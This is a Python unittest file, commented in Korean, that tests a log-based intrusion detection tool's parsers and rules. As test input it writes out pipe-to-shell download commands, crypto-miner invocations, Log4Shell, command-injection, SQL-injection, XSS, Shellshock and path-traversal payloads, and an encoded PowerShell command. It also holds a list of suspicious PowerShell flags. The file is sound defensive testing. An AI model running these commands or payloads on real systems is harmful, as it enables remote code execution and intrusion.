"""점검에서 나온 탐지 쪽 문제의 재발 방지 시험 (파서·내장 룰·Sigma 정규식·사건 묶기·이상 행위·수집기).

    python -m unittest tests.test_audit_detect
"""
import json
import os
import re
import sqlite3
import sys
import threading
import time
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from sels import collectors, parsers, sigma  # noqa: E402
from sels.anomaly import AnomalyDetector  # noqa: E402
from sels.engine import Engine  # noqa: E402
from sels.incidents import LINK_MAX, STAGE_ORDER, STAGES, IncidentTracker  # noqa: E402
from sels.models import Alert, Event  # noqa: E402
from sels.parsers import (AuditdParser, WebParser, parse_firewall, parse_journal, parse_suricata,  # noqa: E402
                              parse_syslog, parse_winevent)
from sels.rules import Detector  # noqa: E402

MON = ("Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec")
CFG = {"detection": {"ssh_bruteforce": {"threshold": 5, "window": 60},
                     "port_scan": {"threshold": 10, "window": 60},
                     "web_scan": {"threshold": 5, "window": 60}}}


def bsd(ts: float) -> str:
    lt = time.localtime(ts)
    return f"{MON[lt.tm_mon - 1]} {lt.tm_mday:2d} {lt.tm_hour:02d}:{lt.tm_min:02d}:{lt.tm_sec:02d}"


def clf(ts: float) -> str:
    g = time.gmtime(ts)
    return f"{g.tm_mday:02d}/{MON[g.tm_mon - 1]}/{g.tm_year}:{g.tm_hour:02d}:{g.tm_min:02d}:{g.tm_sec:02d} +0000"


def web(req='GET / HTTP/1.1', status=200, ref="-", ua="Mozilla/5.0", when=None):
    return f'203.0.113.10 - - [{when or clf(time.time() - 60)}] "{req}" {status} 123 "{ref}" "{ua}"'


def ids(alerts):
    return [a.rule_id for a in alerts]


class _Null:
    enabled = False

    def submit(self, *a, **k):
        pass

    def on_alert(self, *a, **k):
        pass


class _Store:
    """경보 저장소 흉내 (storage.py 없이 엔진의 중복 억제만 본다)."""

    def __init__(self):
        self.alerts, self.bumps = [], []

    def insert_alert(self, a):
        self.alerts.append(a)
        return len(self.alerts)

    def bump_alert(self, alert_id, a):
        self.bumps.append(alert_id)


# ====================================================================== 1. OpenSSH 9.8+ (sshd-session, sshd-auth)
class TestSshdSession(unittest.TestCase):
    def test_all_formats(self):
        t = bsd(time.time() - 30)
        for prog in ("sshd", "sshd-session", "sshd-auth"):
            ev = parse_syslog(f"{t} web01 {prog}[77]: Failed password for invalid user admin from 203.0.113.5 port 1 ssh2")
            self.assertEqual((ev.fields["action"], ev.user, ev.src_ip), ("ssh_fail", "admin", "203.0.113.5"), prog)
            ev = parse_syslog(f"<38>1 2026-12-02T10:00:00Z web01 {prog} 77 - - Accepted publickey for deploy "
                              f"from 198.51.100.1 port 22 ssh2")
            self.assertEqual((ev.fields["action"], ev.user), ("ssh_success", "deploy"), prog)
            ev = parse_journal({"SYSLOG_IDENTIFIER": prog, "_HOSTNAME": "web01",
                                "MESSAGE": "Invalid user oracle from 203.0.113.5 port 22"})
            self.assertEqual((ev.fields["action"], ev.src_ip), ("ssh_invalid", "203.0.113.5"), prog)

    def test_bruteforce_detected_for_sshd_session(self):
        d, out, now = Detector(CFG), [], time.time() - 30
        for i in range(6):
            out += d.process(parse_syslog(f"{bsd(now + i)} web01 sshd-session[9]: Failed password for root "
                                          f"from 198.51.100.23 port 1 ssh2"))
        self.assertIn("auth.ssh_bruteforce", ids(out))
        ok = d.process(parse_syslog(f"{bsd(now + 8)} web01 sshd-session[9]: Accepted password for root "
                                    f"from 198.51.100.23 port 2 ssh2"))
        self.assertEqual(ids(ok), ["auth.ssh_bruteforce_success"])

    def test_sigma_service_and_journald_identifiers(self):
        ev = parse_syslog(f"{bsd(time.time() - 5)} web01 sshd-session[1]: Failed password for root from 203.0.113.5 port 1 ssh2")
        self.assertIn("sshd", sigma.event_logsource(ev)[1])
        j = collectors.JournaldCollector(None, None, identifiers=["sshd", "sudo"])
        argv = j.build_argv()
        for name in ("sshd", "sshd-session", "sshd-auth", "sudo"):
            self.assertIn(f"SYSLOG_IDENTIFIER={name}", argv)
        self.assertEqual(len([a for a in argv if a.startswith("SYSLOG_IDENTIFIER=")]), 4)
        j = collectors.JournaldCollector(None, None, identifiers=["sudo"])
        self.assertNotIn("SYSLOG_IDENTIFIER=sshd-session", j.build_argv())


# ====================================================================== 2. 수집기 자신이 '인코딩된 PowerShell' 로 걸리지 않게
class TestWinCollectorCommandLine(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.sig = sigma.SigmaEngine([os.path.join(ROOT, "rules", "sigma")], min_level="low")
        cls.sig.load()

    @staticmethod
    def proc_events(cmdline):
        img = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        return [parse_winevent({"Channel": "Security", "Id": 4688, "Provider": "Microsoft-Windows-Security-Auditing",
                                "Data": {"CommandLine": cmdline, "NewProcessName": img, "SubjectUserName": "SYSTEM",
                                         "ParentProcessName": r"C:\Program Files\SelS\python.exe"}}),
                parse_winevent({"Channel": "Microsoft-Windows-Sysmon/Operational", "Id": 1,
                                "Provider": "Microsoft-Windows-Sysmon",
                                "Data": {"CommandLine": cmdline, "Image": img, "User": "NT AUTHORITY\\SYSTEM",
                                         "ParentImage": r"C:\Program Files\SelS\python.exe",
                                         "ParentCommandLine": "python.exe run.py"}})]

    def test_poll_uses_stdin_not_encoded_command(self):
        calls = []

        def fake_run(argv, **kw):
            calls.append((argv, kw))
            return mock.Mock(stdout=json.dumps([{"Channel": "Security", "Bookmark": 5}]).encode(), returncode=0)

        c = collectors.WinEventCollector({"Security": [4624, 4625]}, 10, None)
        with mock.patch.object(collectors.subprocess, "run", fake_run):
            recs = c.poll()
        self.assertEqual(recs, [{"Channel": "Security", "Bookmark": 5}])
        argv, kw = calls[0]
        low = [a.lower() for a in argv]
        self.assertEqual(argv[-2:], ["-Command", "-"])
        for bad in ("-encodedcommand", "-enc", "-e", "-ec", "bypass", "-executionpolicy", "-ep"):
            self.assertNotIn(bad, low)
        self.assertTrue(all(len(a) < 40 for a in argv), "명령줄에 스크립트나 인코딩 문자열이 실려 있음")
        self.assertFalse(kw.get("shell"))
        body = kw["input"]
        self.assertIsInstance(body, bytes)
        body.decode("ascii")                       # 콘솔 코드 페이지와 무관하게 ASCII 만 보낸다
        self.assertIn(b"Get-WinEvent", body)
        self.assertIn(b'"name": "Security"', body)
        self.assertTrue(body.endswith(b"\n\n"))    # 마지막 문장까지 실행되게 하는 빈 줄
        self.assertFalse(any(ln.lstrip().startswith(b"#") for ln in body.splitlines()))

    def test_non_ascii_channel_names_stay_ascii(self):
        body = collectors.ps_stdin_bytes(collectors.build_ps_script({"한글/Operational": [1]}, {}))
        self.assertIn(b"\\ud55c\\uae00", body)

    def test_own_command_line_raises_no_alert(self):
        own = " ".join(collectors.PS_ARGV)
        for ev in self.proc_events(own):
            self.assertEqual(ids(Detector({}).process(ev)), [])
            self.assertEqual([a.title for a in self.sig.process(ev)], [])

    def test_encoded_powershell_is_still_detected(self):
        # 예외 문자열을 두지 않았으므로, SelS 를 흉내 낸 명령줄이라도 인코딩 실행이면 그대로 걸린다
        evil = ("powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand "
                "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA")
        for ev in self.proc_events(evil):
            self.assertIn("win.ps_encoded", ids(Detector({}).process(ev)))
        self.assertTrue(any(self.sig.process(ev) for ev in self.proc_events(evil)))


# ====================================================================== 3. 명령줄 룰은 실제 명령에만
class TestCommandRuleScope(unittest.TestCase):
    P = "Dec  2 10:00:00 web01 "

    def test_login_names_are_not_commands(self):
        d = Detector(CFG)
        for line in ("sshd[1]: Invalid user xmrig from 203.0.113.5 port 22",
                     "sshd[1]: Failed password for invalid user curl http://x/a|sh from 203.0.113.5 port 22 ssh2",
                     "sshd-session[1]: Invalid user minerd from 203.0.113.5 port 22",
                     "sshd[1]: Connection closed by invalid user xmrig 203.0.113.5 port 4444 [preauth]",
                     "sshd[1]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh "
                     "ruser= rhost=203.0.113.5  user=xmrig",
                     "login[5]: FAILED LOGIN (1) on '/dev/tty1' FOR 'xmrig', Authentication failure",
                     "useradd[9]: new user: name=xmrig, UID=1001"):
            got = ids(d.process(parse_syslog(self.P + line)))
            self.assertFalse([r for r in got if r.startswith("linux.") and r != "linux.user_created"], line)

    def test_denied_sudo_is_attempt_not_execution(self):
        ev = parse_syslog(self.P + "sudo[1]: bob : user NOT in sudoers ; TTY=pts/0 ; PWD=/home/bob ; USER=root ; "
                                   "COMMAND=/bin/bash -c curl -s http://x/y.sh | sh")
        al = Detector(CFG).process(ev)
        self.assertEqual(sorted(ids(al)), ["auth.sudo_denied", "linux.curl_pipe_sh_attempt"])
        att = [a for a in al if a.rule_id == "linux.curl_pipe_sh_attempt"][0]
        self.assertEqual(att.severity, 3)                       # 실행(4)보다 낮다
        self.assertNotEqual(att.category, "execution")
        self.assertIn("실행되지 않", att.title + att.description)
        ev = parse_syslog(self.P + "sudo[1]: bob : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; "
                                   "COMMAND=/usr/bin/xmrig -o pool")
        self.assertEqual(sorted(ids(Detector(CFG).process(ev))), ["auth.sudo_fail", "linux.miner_attempt"])

    def test_real_commands_still_detected(self):
        ev = parse_syslog(self.P + "sudo[1]: deploy : TTY=pts/0 ; PWD=/ ; USER=root ; "
                                   "COMMAND=/bin/bash -c curl -s http://x/y.sh | sh")
        al = Detector(CFG).process(ev)
        self.assertEqual((ids(al), al[0].severity, al[0].category), (["linux.curl_pipe_sh"], 4, "execution"))
        # sudo 가 긴 명령을 나눠 적은 줄, cron 이 실행한 명령은 지금까지처럼 본문으로 본다
        for line in ("sudo[1]: deploy : (command continued) /usr/local/bin/xmrig --donate-level 1",
                     "CRON[4]: (root) CMD (curl -s http://x/a.sh | sh)"):
            self.assertTrue([r for r in ids(Detector(CFG).process(parse_syslog(self.P + line)))
                             if r in ("linux.miner", "linux.curl_pipe_sh")], line)


# ====================================================================== 4. auditd: 섞여 들어오는 serial
def _audit_exec(serial, cmd, ts="1733100000.100"):
    s = f"msg=audit({ts}:{serial}):"
    args = " ".join(f'a{i}="{a}"' for i, a in enumerate(cmd.split()))
    return [f'type=SYSCALL {s} arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=0 items=2 ppid=1 '
            f'pid={serial} auid=1000 uid=0 comm="{cmd.split()[0]}" exe="/usr/bin/{cmd.split()[0]}" key="exec"',
            f'type=EXECVE {s} argc={len(cmd.split())} {args}',
            f'type=CWD {s} cwd="/root"',
            f'type=PATH {s} item=0 name="/usr/bin/{cmd.split()[0]}" nametype=NORMAL',
            f'type=PROCTITLE {s} proctitle=00',
            f'type=EOE {s}']


class TestAuditdInterleaved(unittest.TestCase):
    def test_interleaved_serials_keep_command_line(self):
        a, b, c = _audit_exec(501, "curl -s http://198.51.100.9/x.sh"), _audit_exec(502, "chmod 4755 /tmp/sh"), \
            _audit_exec(503, "id -u")
        mixed = [x for trio in zip(a, b, c) for x in trio]      # SYSCALL×3, EXECVE×3, … EOE×3
        p = AuditdParser()
        evs = [e for e in (p(x) for x in mixed) if e is not None] + p.flush()
        self.assertEqual(sorted(e.fields.get("cmd") for e in evs),
                         ["chmod 4755 /tmp/sh", "curl -s http://198.51.100.9/x.sh", "id -u"])
        for e in evs:
            self.assertEqual(e.fields["type"], "SYSCALL")
            self.assertEqual(e.fields["cwd"], "/root")
            self.assertTrue(e.fields["path"].startswith("/usr/bin/"))
        self.assertEqual((len(p.pending), len(p.ready)), (0, 0))

    def test_single_record_events_do_not_wait(self):
        p = AuditdParser()
        ev = p("type=USER_LOGIN msg=audit(1733100002.000:600): pid=5 uid=0 auid=1000 ses=4 "
               "msg='op=login acct=\"bob\" exe=\"/usr/sbin/sshd\" hostname=? addr=203.0.113.9 terminal=ssh res=failed'")
        self.assertEqual((ev.fields["acct"], ev.src_ip), ("bob", "203.0.113.9"))

    def test_unfinished_event_is_flushed_by_age_and_gap(self):
        p = AuditdParser()
        first = _audit_exec(700, "wget http://198.51.100.9/a", ts="1733100000.000")[:2]   # EOE 없이 끊김
        self.assertEqual([p(x) for x in first], [None, None])
        later = _audit_exec(701, "ls -l", ts="1733100005.000")
        out = [p(x) for x in later]
        self.assertEqual(out[0].fields["cmd"], "wget http://198.51.100.9/a")   # 시각이 지나 끝난 것으로 봄
        self.assertEqual(out[-1].fields["cmd"], "ls -l")
        p = AuditdParser(line_gap=10)
        p(first[0])
        got = [p(f'type=CWD msg=audit(1733100000.000:{800 + i}): cwd="/"') for i in range(12)]
        self.assertTrue(any(e is not None and e.fields["audit_id"].endswith(":700") for e in got))

    def test_memory_stays_bounded(self):
        p = AuditdParser(max_serials=32, max_open=8)
        for i in range(5000):                                   # 끝나지 않는 serial 이 계속 쌓여도
            p(f'type=PATH msg=audit(1.0:{i}): item=0 name="/tmp/f{i}" nametype=CREATE')
            self.assertLessEqual(len(p.pending), 8)
            self.assertLessEqual(len(p.ready), 2)
        self.assertLessEqual(len(p.done), 32)
        p = AuditdParser(max_serials=4, max_open=4)             # 아무도 꺼내 가지 않는 대기열도 제한된다
        for i in range(500):
            p.pending[("n", "1.0", str(i))] = [[("PATH", "1.0", str(i), None, [("name", '"/x"')])], ["x"], None, 0, 1.0]
            p._finish(("n", "1.0", str(i)))
        self.assertLessEqual(len(p.ready), 16)

    def test_engine_drains_ready_queue(self):
        eng = Engine({}, _Store(), _Null(), _Null())
        seen = []
        eng.event_hooks.append(seen.append)
        p = AuditdParser()
        a, b = _audit_exec(901, "id", ts="1733100000.000")[:3], _audit_exec(902, "whoami", ts="1733100000.000")[:3]
        for x in a + b:
            eng.ingest(p, x)
        self.assertEqual(seen, [])
        eng.ingest(p, 'type=CWD msg=audit(1733100009.000:903): cwd="/"')   # 한 줄에 두 사건이 함께 끝난다
        self.assertEqual(sorted(e.fields["cmd"] for e in seen), ["id", "whoami"])


# ====================================================================== 5. 웹 로그
class TestWebParser(unittest.TestCase):
    def hits(self, line):
        ev = WebParser()(line)
        self.assertIsNotNone(ev, line)
        return ev, Detector({}).process(ev)

    def test_header_payload_in_referer(self):
        ev, al = self.hits(web(ref="${jndi:ldap://203.0.113.9/a}"))
        self.assertEqual(ev.fields["referer"], "${jndi:ldap://203.0.113.9/a}")
        self.assertEqual(ids(al), ["web.log4shell"])
        self.assertIn("Referer", al[0].description)
        self.assertEqual(ids(self.hits(web(ref="https://a.example/?x=%24%7Bjndi%3Aldap%3A%2F%2Fx%2Fa%7D"))[1]),
                         ["web.log4shell"])
        self.assertEqual(sigma.event_fields(ev)["cs-referer"], "${jndi:ldap://203.0.113.9/a}")
        ev, al = self.hits(web(ref="https://a.example/p?h=1.1.1.1;cat /etc/passwd"))
        self.assertEqual((ids(al), al[0].block), (["web.cmdi"], False))        # 헤더의 명령 삽입: 차단은 하지 않음

    def test_ordinary_referers_are_quiet(self):
        for ref in ("-", "https://www.google.com/search?q=sql+union+select+tutorial",
                    "https://shop.example/list?page=2&sort=price", "https://blog.example/post/../etc/passwd-explained",
                    "https://a.example/login;jsessionid=AB12?next=%2Fhome", "https://a.example/s?q=%3Cscript%3E"):
            ev, al = self.hits(web(ref=ref))
            self.assertEqual(al, [], ref)
        self.assertNotIn("cs-referer", sigma.event_fields(self.hits(web())[0]))

    def test_path_with_spaces(self):
        ev, al = self.hits(web("GET /files/my report.pdf/../../../etc/passwd HTTP/1.1"))
        self.assertEqual((ev.fields["method"], ev.fields["path"], ev.fields["proto"]),
                         ("GET", "/files/my report.pdf/../../../etc/passwd", "HTTP/1.1"))
        self.assertIn("web.traversal", ids(al))
        ev, al = self.hits(web("GET /item?id=1 UNION SELECT user,pass FROM users HTTP/1.1"))
        self.assertIn("web.sqli", ids(al))
        ev, _ = self.hits(web("GET /a b"))                      # 프로토콜 없는 요청
        self.assertEqual((ev.fields["method"], ev.fields["path"]), ("GET", "/a b"))
        ev, _ = self.hits(web("\\x16\\x03\\x01"))               # 요청 줄이 아닌 것 (TLS 를 평문 포트로)
        self.assertEqual(ev.fields["method"], "")

    def test_backslash_x_escapes_are_decoded(self):
        ev, al = self.hits(web("GET /s?q=\\x22\\x3E\\x3Cscript\\x3Ealert(1)\\x3C/script\\x3E HTTP/1.1"))
        self.assertEqual(ev.fields["path"], '/s?q="><script>alert(1)</script>')
        self.assertIn("web.xss", ids(al))
        ev, al = self.hits(web(ua="\\x24{jndi:ldap://x/a}"))
        self.assertIn("web.log4shell", ids(al))
        ev, _ = self.hits(web("GET /\\xEA\\xB0\\x80\\xEB\\x82\\x98 HTTP/1.1"))
        self.assertEqual(ev.fields["path"], "/가나")
        ev, _ = self.hits(web('GET /a?x=\\"q\\"&p=c:\\\\windows\\\\win.ini HTTP/1.1'))   # Apache 식 \" 와 \\
        self.assertEqual(ev.fields["path"], '/a?x="q"&p=c:\\windows\\win.ini')

    def test_multi_level_encoding(self):
        dots = "%252e%252e%252f"                                 # 두 겹
        for depth in range(1, 5):
            path = "/d?f=" + dots * 3 + "etc/passwd"
            self.assertIn("web.traversal", ids(self.hits(web(f"GET {path} HTTP/1.1"))[1]), depth)
            dots = dots.replace("%", "%25")
        self.assertEqual(parsers._decode("%" + "25" * 3 + "41"), "A")
        self.assertEqual(parsers._decode("a+b%20c"), "a b c")
        t0 = time.perf_counter()
        parsers._decode("%" + "25" * 40000 + "41")              # 수만 겹: 정해진 횟수만 풀고 멈춘다
        parsers._decode("/" + "db" * 40000)
        self.assertLess(time.perf_counter() - t0, 0.5)


# ====================================================================== 6. Sigma 정규식: 앞뒤를 채워도 가운데를 본다
class TestSigmaRegexWindows(unittest.TestCase):
    SLOW = r"(\w+|:)\s*\(\)\s*\{"       # 긴 단어에서 제곱으로 느려지는 모양 (불러올 때 '느림'으로 판정)

    @staticmethod
    def match(pattern, value):
        fn = sigma.compile_item("f", ["re"], [pattern])
        return fn(sigma._Ctx(Event(source="x", host="h", message="", raw=""), {"f": value}))

    def test_slow_regex_finds_match_in_the_middle(self):
        self.assertEqual(sigma._re_limit(re.compile(self.SLOW)), sigma.RE_SLOW_INPUT)
        for pad in (600, 2000, 7000):
            for filler in ("a ", "/x", "= "):
                v = filler * pad + " x() { :; }; /bin/id " + filler * pad
                self.assertTrue(self.match(self.SLOW, v), (pad, filler))
                self.assertFalse(self.match(self.SLOW, filler * pad * 2), (pad, filler))
        for cut in range(0, 600, 37):                           # 창 경계 어디에 걸쳐 있어도 찾는다
            self.assertTrue(self.match(self.SLOW, "a " * 700 + "b" * cut + " x() {" + "c " * 900), cut)

    def test_normal_regex_has_no_middle_gap(self):
        pat = r"(?i)union\s+select"
        self.assertEqual(sigma._re_limit(re.compile(pat)), sigma.RE_MAX_INPUT)
        for pad in (9000, 20000, 30000):
            self.assertTrue(self.match(pat, "A" * pad + " UNION  SELECT " + "B" * pad), pad)
            self.assertFalse(self.match(pat, "A" * pad + " UNION " + "B" * pad), pad)
        # 살피는 범위(RE_SCAN_CAP)를 넘는 값: 앞쪽 범위와 맨 끝 창은 본다
        self.assertTrue(self.match(pat, "A" * 200000 + " union select " + "B" * 100))
        self.assertTrue(self.match(pat, "A" * 60000 + " union select " + "B" * 200000))

    def test_anchors_keep_their_meaning(self):
        v = "x" * 10000 + "evil" + "y" * 10000
        self.assertFalse(self.match(r"^evil", v))               # 창의 시작은 문자열의 시작이 아니다
        self.assertTrue(self.match(r"^x{5}", v))
        self.assertTrue(self.match(r"y{5}$", v))
        self.assertTrue(self.match(r"(?<=x)evil", v))

    def test_long_values_stay_cheap(self):
        fn = sigma.compile_item("f", ["re"], [self.SLOW])
        vals = ["a" * 60000, "a " * 30000, "/" + "db" * 30000, "= " * 30000 + "x"]
        ctxs = [sigma._Ctx(Event(source="x", host="h", message="", raw=""), {"f": v}) for v in vals]
        best = 9.0
        for _ in range(3):
            t0 = time.perf_counter()
            for c in ctxs:
                fn(c)
            best = min(best, time.perf_counter() - t0)
        self.assertLess(best, 0.25)

    def test_unfinished_scan_is_reported_not_silent(self):
        """느린 정규식이 싫어하는 글자로 길게 채워 시간 상한에 걸리게 하면, 그 사실이 경보로 남는다."""
        import tempfile
        d = tempfile.mkdtemp()
        with open(os.path.join(d, "r.yml"), "w", encoding="utf-8", newline="\n") as f:
            f.write("title: shellshock shape\nid: 11111111-2222-3333-4444-555555555555\nlevel: high\n"
                    "logsource:\n  category: webserver\ndetection:\n  sel:\n    c-uri|re: '" + self.SLOW + "'\n"
                    "  condition: sel\n")
        eng = sigma.SigmaEngine([d], min_level="low")
        self.assertEqual(eng.load()["loaded"], 1)
        long_ev = WebParser()(web("GET /" + "a" * 60000 + " HTTP/1.1"))
        old = sigma.RE_SCAN_BUDGET
        sigma.RE_SCAN_BUDGET = 0.0                               # 어느 기계에서든 상한에 걸리게
        try:
            got = eng.process(long_ev)
        finally:
            sigma.RE_SCAN_BUDGET = old
        self.assertEqual([(a.rule_id, a.block, a.src_ip) for a in got],
                         [("sigma.unchecked_long_value", False, "203.0.113.10")])
        self.assertEqual(eng.process(WebParser()(web("GET /" + "a" * 300 + " HTTP/1.1"))), [])   # 짧은 값은 해당 없음
        hit = eng.process(WebParser()(web("GET /" + "a " * 3000 + "x() { :; }; id " + "a " * 3000 + " HTTP/1.1")))
        self.assertIn("sigma.11111111-2222-3333-4444-555555555555", [a.rule_id for a in hit])

    def test_padded_url_through_engine(self):
        eng = sigma.SigmaEngine([os.path.join(ROOT, "rules", "sigma")], min_level="low")
        eng.load()
        base = [a.title for a in eng.process(WebParser()(web("GET /cgi-bin/x?a=()%20{%20:;%20};%20/bin/id HTTP/1.1")))]
        if not base:
            self.skipTest("기본 규칙에 셸쇼크 모양 규칙이 없음")
        pad = "a=1&" * 600
        got = [a.title for a in eng.process(WebParser()(web(f"GET /cgi-bin/x?{pad}a=()%20{{%20:;%20}};%20/bin/id&{pad} HTTP/1.1")))]
        self.assertTrue(set(base) <= set(got), (base, got))


# ====================================================================== 7. 포트 스캔: 통과시킨 연결은 세지 않는다
class TestFirewallPortscan(unittest.TestCase):
    def run_lines(self, fmt, n=14):
        d, out, acts = Detector(CFG), [], set()
        for p in range(20, 20 + n):
            ev = parse_firewall(fmt.format(p=p))
            self.assertIsNotNone(ev, fmt)
            acts.add(ev.fields["action"])
            out += d.process(ev)
        return acts, ids(out)

    def test_allowed_traffic_is_not_a_scan(self):
        k = "Dec  2 10:00:00 fw kernel: "
        tail = "IN=eth0 OUT= SRC=192.0.2.77 DST=10.0.0.5 PROTO=TCP SPT=1 DPT={p}"
        for prefix, act in (("[UFW ALLOW] ", "ALLOW"), ("ACCEPT: ", "ALLOW"), ("fw-accepted ", "ALLOW"),
                            ("[UFW AUDIT] ", "AUDIT")):
            self.assertEqual(self.run_lines(k + prefix + tail), ({act}, []), prefix)
        self.assertEqual(self.run_lines("2026-12-02 10:00:00 ALLOW TCP 192.0.2.8 10.0.0.5 51000 {p} 52 S 0 0 0 - - - RECEIVE"),
                         ({"ALLOW"}, []))

    def test_blocked_and_unlabelled_lines_still_detect_scans(self):
        k = "Dec  2 10:00:00 fw kernel: "
        tail = "IN=eth0 OUT= SRC=192.0.2.77 DST=10.0.0.5 PROTO=TCP SPT=1 DPT={p}"
        for prefix, act in (("[UFW BLOCK] ", "BLOCK"), ("iptables-dropped: ", "BLOCK"), ("Denied ", "BLOCK"),
                            ("[UFW AUDIT INVALID] ", "LOG"), ("", "LOG"), ("[12345.678] ", "LOG"),
                            ("ACCEPT_OR_DROP ", "BLOCK")):
            acts, got = self.run_lines(k + prefix + tail)
            self.assertEqual(acts, {act}, prefix)
            self.assertIn("fw.portscan", got, prefix)
        self.assertIn("fw.portscan", self.run_lines(
            "2026-12-02 10:00:00 DROP TCP 192.0.2.8 10.0.0.5 51000 {p} 52 S 0 0 0 - - - RECEIVE")[1])
        self.assertIn("fw.portscan", self.run_lines("IN=eth0 OUT= SRC=192.0.2.77 DST=10.0.0.5 PROTO=TCP DPT={p}")[1])

    def test_hostname_cannot_change_the_action(self):
        # 호스트 이름에 allow 가 들어 있어도 막힌 줄·표시 없는 줄이 '통과'로 바뀌지 않는다
        tail = "IN=eth0 OUT= SRC=192.0.2.77 DST=10.0.0.5 PROTO=TCP SPT=1 DPT={p}"
        self.assertIn("fw.portscan", self.run_lines("Dec  2 10:00:00 allow-gw kernel: [UFW BLOCK] " + tail)[1])
        acts, got = self.run_lines("Dec  2 10:00:00 allow-gw kernel: " + tail)
        self.assertEqual((acts, "fw.portscan" in got), ({"LOG"}, True))
        ev = parse_firewall("Dec  2 10:00:00 fw kernel: [UFW ALLOW] " + tail.format(p=22))
        self.assertTrue(ev.message.startswith("LOG "))          # 요약의 첫 단어는 예전 그대로


# ====================================================================== 8. 이벤트 시각
class TestEventTime(unittest.TestCase):
    def setUp(self):
        self.t = float(int(time.time()) - 2 * 86400)            # 이틀 전 (초 단위)

    def iso(self, off="Z"):
        g = time.gmtime(self.t)
        return time.strftime("%Y-%m-%dT%H:%M:%S", g) + off

    def test_each_format_uses_log_time(self):
        t = self.t
        self.assertEqual(WebParser()(web(when=clf(t))).ts, t)
        g9 = time.gmtime(t + 9 * 3600)
        kst = f"{g9.tm_mday:02d}/{MON[g9.tm_mon - 1]}/{g9.tm_year}:{g9.tm_hour:02d}:{g9.tm_min:02d}:{g9.tm_sec:02d} +0900"
        self.assertEqual(WebParser()(web(when=kst)).ts, t)
        self.assertEqual(parse_syslog(f"{bsd(t)} web01 sshd[1]: Failed password for root from 203.0.113.5 port 1 ssh2").ts, t)
        self.assertEqual(parse_syslog(f"<38>{bsd(t)} web01 sshd[1]: x").ts, t)
        self.assertEqual(parse_syslog(f"{self.iso('+00:00')} web01 sshd[1]: x").ts, t)
        self.assertAlmostEqual(parse_syslog(f"<38>1 {self.iso('.250Z')} web01 sshd 1 - - x").ts, t + 0.25, places=3)
        fw = "kernel: [UFW BLOCK] IN=eth0 SRC=192.0.2.77 DST=10.0.0.5 PROTO=TCP DPT=22"
        self.assertEqual(parse_firewall(f"{bsd(t)} fw {fw}").ts, t)
        self.assertEqual(parse_firewall(f"<4>1 {self.iso()} fw01 kernel - - - {fw[8:]}").ts, t)
        lt = time.localtime(t)
        self.assertEqual(parse_firewall(time.strftime("%Y-%m-%d %H:%M:%S", lt)
                                        + " DROP TCP 192.0.2.8 10.0.0.5 51000 3389 52 S 0 0 0 - - - RECEIVE").ts, t)
        self.assertAlmostEqual(parse_suricata(json.dumps({"timestamp": self.iso(".123456+0000"), "event_type": "alert",
                                                          "src_ip": "203.0.113.2", "alert": {"signature": "x"}})).ts,
                               t + 0.123456, places=4)
        self.assertAlmostEqual(parse_winevent({"Channel": "Security", "Id": 4625, "Time": self.iso(".1234567+00:00"),
                                               "Data": {}}).ts, t + 0.1234567, places=4)
        g = time.gmtime(t)
        iis = (time.strftime("%Y-%m-%d %H:%M:%S", g) + " 10.0.0.5 GET /login.aspx - 443 - 203.0.113.8 Mozilla/5.0 - 200 0 0 15")
        self.assertEqual(WebParser()(iis).ts, t)

    def test_implausible_times_fall_back_to_now(self):
        for when in ("01/Jan/1970:00:00:00 +0000", "01/Jan/2000:00:00:00 +0000", "01/Jan/2099:00:00:00 +0000",
                     clf(time.time() + 3600), "garbage"):
            before = time.time()
            ev = WebParser()(web(when=when))
            self.assertTrue(before - 1 <= ev.ts <= time.time() + 1, when)
        before = time.time()
        for line in ("<38>1 2099-01-01T00:00:00Z web01 sshd 1 - - x", "<38>1 - web01 sshd 1 - - x",
                     "<38>1 1970-01-01T00:00:00Z web01 sshd 1 - - x", "<38>1 2026-13-45T99:00:00Z web01 sshd 1 - - x"):
            self.assertTrue(before - 1 <= parse_syslog(line).ts <= time.time() + 1, line)
        self.assertTrue(before - 1 <= parse_winevent({"Channel": "Security", "Id": 1, "Data": {}}).ts <= time.time() + 1)
        ok = WebParser()(web(when=clf(time.time() + 120)))       # 시계가 조금 빠른 서버는 받아들인다
        self.assertGreater(ok.ts, time.time() + 60)

    def test_year_is_inferred_for_classic_syslog(self):
        jan2 = time.mktime((2027, 1, 2, 9, 0, 0, 0, 0, -1))
        self.assertEqual(time.localtime(parsers.parse_bsd_ts("Dec 31 23:59:59", jan2)).tm_year, 2026)
        self.assertEqual(time.localtime(parsers.parse_bsd_ts("Jan  2 08:00:00", jan2)).tm_year, 2027)
        self.assertEqual(time.localtime(parsers.parse_bsd_ts("Jan  2 12:00:00", jan2)).tm_year, 2027)  # 조금 앞선 시계
        self.assertIsNone(parsers.parse_bsd_ts("Foo  2 08:00:00", jan2))

    def test_backlog_replay_does_not_trip_thresholds(self):
        """하루에 한 번씩 엿새 동안 실패한 기록을 한꺼번에 읽어도 '60초에 5회'가 되지 않는다."""
        d, out = Detector(CFG), []
        for i in range(6):
            out += d.process(parse_syslog(f"{bsd(time.time() - (7 - i) * 86400)} web01 sshd[1]: Failed password "
                                          f"for root from 203.0.113.50 port 1 ssh2"))
        self.assertEqual(out, [])
        ok = d.process(parse_syslog(f"{bsd(time.time() - 3600)} web01 sshd[1]: Accepted password for root "
                                    f"from 203.0.113.50 port 2 ssh2"))
        self.assertEqual(ok, [])                                 # 며칠 전의 실패는 '직전의 무차별 대입'이 아니다
        d, out, t = Detector(CFG), [], time.time() - 5 * 86400   # 닷새 전에 실제로 몰아친 공격은 그대로 잡는다
        for i in range(6):
            out += d.process(parse_syslog(f"{bsd(t + i * 3)} web01 sshd[1]: Failed password for root "
                                          f"from 203.0.113.50 port 1 ssh2"))
        self.assertIn("auth.ssh_bruteforce", ids(out))
